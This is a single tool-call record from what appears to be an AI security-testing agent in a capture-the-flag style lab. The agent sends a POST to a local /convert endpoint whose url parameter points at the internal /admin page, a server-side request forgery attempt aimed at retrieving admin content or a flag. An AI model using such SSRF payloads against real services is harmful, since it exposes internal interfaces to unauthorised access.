# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 利用/convert的url参数发起SSRF访问localhost admin

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 观察是否返回admin页面内容或flag","directly_call_identifier":"ssrf_convert_admin","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","method":"POST","post-params":"url=http://127.0.0.1:32817/admin\u0026markdown_text=test","redirect-times":0,"timeout":15,"url":"http://127.0.0.1:32817/convert"},"human_readable_thought":"利用/convert的url参数发起SSRF访问localhost admin","identifier":"ssrf_convert_url","next_movements":[{"id":"test_ssrf_via_convert_url","op":"doing"}],"server_name":"yakit"}
```

